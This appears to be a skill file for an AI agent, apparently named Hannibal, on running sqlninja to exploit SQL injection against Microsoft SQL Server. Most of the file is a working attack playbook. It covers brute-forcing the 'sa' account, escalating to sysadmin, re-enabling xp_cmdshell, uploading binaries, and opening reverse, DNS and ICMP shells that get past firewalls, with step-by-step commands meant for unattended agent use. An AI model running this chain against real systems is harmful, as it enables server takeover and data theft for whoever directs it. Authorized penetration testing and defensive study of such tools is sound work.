---
name: sqlninja
description: Use this skill whenever a task involves exploiting SQL injection specifically against Microsoft SQL Server (MSSQL), taking over an MSSQL backend, fingerprinting a SQL Server, brute-forcing the 'sa' account, re-enabling or abusing xp_cmdshell, escalating to sysadmin, or getting an OS shell (direct/reverse/DNS/ICMP) through an MSSQL injection point, or any use of sqlninja. Trigger on phrases like "exploit this MSSQL injection", "take over the SQL Server", "enable xp_cmdshell", "brute force the sa password", "get a shell through SQL Server", "escalate to sysadmin on MSSQL", or any mention of sqlninja directly — even if the user doesn't name it, when the task is MSSQL-specific injection exploitation and takeover. For non-MSSQL or general SQLi detection, prefer sqlmap.
---

# Sqlninja

## What It Is

Sqlninja is a specialized exploitation tool for SQL injection against **Microsoft SQL Server** backends. Where a generic scanner finds the flaw, sqlninja weaponizes it: fingerprinting the server, brute-forcing `sa`, escalating to sysadmin, re-enabling `xp_cmdshell`, and pivoting to direct/reverse/DNS/ICMP OS shells — including bypassing egress filtering.

**Check installed:** `sqlninja --version` (or `which sqlninja`)
**No root required** to run, though reverse/ICMP shells and binding low local ports may need privileges on the attacker box. It actively sends crafted requests to the target web app — an **active, intrusive** MSSQL attack.

---

## How It Works

1. **Config first** — sqlninja is driven by a configuration file (default `sqlninja.conf`) that describes the vulnerable request: target host/port, the injectable page/parameter, and the SQL string fragments (`stringstart`/`stringend`) that wrap the injection, plus your local IP for shells.
2. **Test** — `-m test` confirms the injection actually executes on the server.
3. **Fingerprint** — `-m fingerprint` identifies the SQL Server version, the user context, and whether you are `sa`/sysadmin.
4. **Gain privilege** — `-m bruteforce` cracks the `sa` password; `-m escalation` adds the current login to the sysadmin role (needs `sa` creds).
5. **Enable execution** — `-m resurrectxp` recreates/re-enables `xp_cmdshell`.
6. **Shell** — `dirshell`/`revshell`/`dnstunnel`/`icmpshell` deliver OS command access, choosing a channel that survives the target's firewall (use `backscan` to find an allowed outbound port).

**Default behavior:** sqlninja does nothing without a mode (`-m`) and a config. There is no autopilot — you run the modes in sequence (test → fingerprint → escalate → resurrectxp → shell).

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `sqlninja -m <mode> -f <configfile>`. Each mode is a discrete step; run them in order and parse the textual result of each before proceeding.
- **Interactivity:** some modes (e.g. shells, bruteforce wordlist prompts) expect input; provide `-p`/`-w` and a complete config to keep runs unattended where possible. Shell modes are persistent sessions — treat them like a listener, not a one-shot command.
- **Privileges:** none on the target to start; reverse/ICMP shells may need local root for raw sockets/low ports.
- **Timeouts:** `test`/`fingerprint` ~seconds–a minute; `bruteforce` depends on wordlist size (minutes–hours); shells run until closed. Bound bruteforce by wordlist; don't wrap shells in short timeouts.
- **Exit codes:** not a reliable success oracle — sqlninja reports outcome in its text output ("injection appears to work", version strings, "xp_cmdshell is now available"). Parse stdout, not the exit status.
- **Nothing-found vs failure:** "injection does not seem to work" = the configured injection point isn't exploitable (often a wrong `stringstart`/`stringend` or non-MSSQL backend) — a negative result, not a crash. A failure is a malformed config, unreachable host, or missing dependency printed to stderr.
- **Cleanup:** escalation changes role membership; `resurrectxp` re-enables `xp_cmdshell`; upload drops binaries. **Revert these** — remove uploaded files, disable `xp_cmdshell` if you enabled it, undo role changes — and record them in reporting.
- **Chain output to:** Metasploit (`-m metasploit` integrates; or hand off a shell), cracked `sa` creds → CrackMapExec/`mssqlclient.py`/`sqsh` for direct DB access, OS shell → standard Windows post-exploitation. Use sqlmap for non-MSSQL or for detection/dumping; sqlninja for MSSQL takeover.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Confirm the injection runs | `sqlninja -m test -f sqlninja.conf` |
| Identify version / privilege context | `sqlninja -m fingerprint -f sqlninja.conf` |
| Crack the `sa` password | `sqlninja -m bruteforce -w wordlist.txt -f sqlninja.conf` |
| Add current user to sysadmin (have `sa`) | `sqlninja -m escalation -p <sa_pass> -f sqlninja.conf` |
| Re-enable `xp_cmdshell` | `sqlninja -m resurrectxp -f sqlninja.conf` |
| Find an allowed outbound port | `sqlninja -m backscan -f sqlninja.conf` |
| Direct (bind) OS shell | `sqlninja -m dirshell -f sqlninja.conf` |
| Reverse OS shell to you | `sqlninja -m revshell -f sqlninja.conf` |
| Shell over DNS (tight egress) | `sqlninja -m dnstunnel -f sqlninja.conf` |
| Shell over ICMP (tight egress) | `sqlninja -m icmpshell -f sqlninja.conf` |
| Upload a local executable | `sqlninja -m upload -f sqlninja.conf` |
| Single OS command | `sqlninja -m sqlcmd -c '<cmd>' -f sqlninja.conf` |
| Hand off to Metasploit | `sqlninja -m metasploit -f sqlninja.conf` |
| Debug what it's sending | add `-v` (or `-d <1-3>`) |

---

## Modes (`-m`)

| Short | Long | What it does |
|-------|------|--------------|
| `t` | `test` | Verify the configured injection actually executes |
| `f` | `fingerprint` | Identify SQL Server version, current user, sysadmin/`sa` status |
| `b` | `bruteforce` | Brute-force the `sa` password (needs a wordlist via `-w`) |
| `e` | `escalation` | Add the current DB login to the `sysadmin` role (needs `sa` creds) |
| `x` | `resurrectxp` | Recreate / re-enable the `xp_cmdshell` extended procedure |
| `u` | `upload` | Upload a binary to the target (via debug-script reconstruction) |
| `s` | `dirshell` | Direct (bind) command shell on a target port |
| `k` | `backscan` | Probe for an open **outbound** port (find a reverse-shell channel) |
| `r` | `revshell` | Reverse command shell back to your `lhost` |
| `d` | `dnstunnel` | Reverse shell tunneled over DNS (defeats strict egress filtering) |
| `i` | `icmpshell` | Reverse shell tunneled over ICMP |
| `c` | `sqlcmd` | Run a single OS command (`-c '<cmd>'`) |
| `m` | `metasploit` | Launch a Metasploit payload (e.g. VNC injection) |

> Mode letters can vary slightly by build — confirm with `sqlninja -h` / the man page on the installed version.

---

## Options

| Flag | Description |
|------|-------------|
| `-m <mode>` | Attack mode (see table; short letter or long name) |
| `-f <file>` | Configuration file (default `sqlninja.conf`) — **required** |
| `-p <password>` | Provide the `sa` password (skip bruteforce; for `escalation`) |
| `-w <wordlist>` | Wordlist for `bruteforce` mode |
| `-c <cmd>` | OS command to run in `sqlcmd` mode |
| `-v` | Verbose output |
| `-d <1-3>` | Debug level — show generated SQL / HTTP for troubleshooting |
| `-g` | Generate a debug script (useful for the `upload` path) |

---

## Configuration File

Sqlninja reads everything about the target from the config (commonly `sqlninja.conf`; a `sqlninja.conf.example` ships with the tool to copy and edit). Key directives include:

| Directive | Purpose |
|-----------|---------|
| `host` | Target web server hostname/IP |
| `port` | Target web port (80/443) |
| `page` | Path to the vulnerable script (e.g. `/vuln.asp`) |
| `stringstart` | The request fragment **before** the injection point |
| `stringend` | The request fragment **after** the injection point |
| `local_host` / `lhost` | Your IP for reverse shells |
| `device` | Local network interface for shells |
| `msfpath` | Path to Metasploit (for `metasploit` mode) |
| `sqlcmdesc` / SSL / proxy / auth | Optional: HTTPS, proxy, HTTP auth, encoding tweaks |

Edit `sqlninja.conf` so `stringstart`+`<injection>`+`stringend` reproduces a working injected request, then start with `-m test`. Confirm exact directive names against the example file shipped with your build.

---

## Common Commands

```bash
# 0) Copy and edit the example config to describe the vulnerable request
cp /usr/share/sqlninja/sqlninja.conf.example sqlninja.conf
# ...edit host/port/page/stringstart/stringend/lhost...

# 1) Confirm the injection executes
sqlninja -m test -f sqlninja.conf

# 2) Fingerprint version + privilege context
sqlninja -m fingerprint -f sqlninja.conf

# 3) If not sa, brute-force it
sqlninja -m bruteforce -w /usr/share/wordlists/sa_passwords.txt -f sqlninja.conf

# 4) Escalate current login to sysadmin (with sa creds)
sqlninja -m escalation -p 'S@Pass123' -f sqlninja.conf

# 5) Re-enable command execution
sqlninja -m resurrectxp -f sqlninja.conf

# 6) Find an allowed outbound port for a reverse shell
sqlninja -m backscan -f sqlninja.conf

# 7) Get a shell (reverse; fall back to dns/icmp under strict egress)
sqlninja -m revshell -f sqlninja.conf
sqlninja -m dnstunnel -f sqlninja.conf

# Single command instead of a full shell
sqlninja -m sqlcmd -c 'whoami' -f sqlninja.conf

# Debug what is actually being sent
sqlninja -m test -d 3 -f sqlninja.conf
```

---

## Caveats

- **Authorization is mandatory and this is takeover, not just testing.** Sqlninja modifies server privileges, re-enables `xp_cmdshell`, runs OS commands, and uploads binaries. Run only against systems with explicit written authorization — unauthorized use is illegal.
- **MSSQL only.** It targets Microsoft SQL Server backends specifically. For other DBMSs, or for detection/dumping, use sqlmap.
- **Config accuracy is everything.** Most "it doesn't work" results are a wrong `stringstart`/`stringend`, page, or port — get a clean injected request first, verify with `-m test`, and use `-d` to inspect the generated SQL.
- **It changes the target — clean up.** Escalation, `resurrectxp`, and upload leave real changes (sysadmin membership, enabled `xp_cmdshell`, dropped files). Revert them and document everything in the report.
- **Loud and detectable.** Bruteforce, repeated injection, and command execution are heavily logged and commonly flagged by MSSQL auditing and EDR.
- **Egress-bypass shells are aggressive.** DNS/ICMP tunneling is designed to defeat firewalls; only use within agreed scope and rules of engagement.
- **Older tool.** Sqlninja is mature/legacy; confirm modes and config directives with `sqlninja -h` and the shipped example on your install before relying on them.
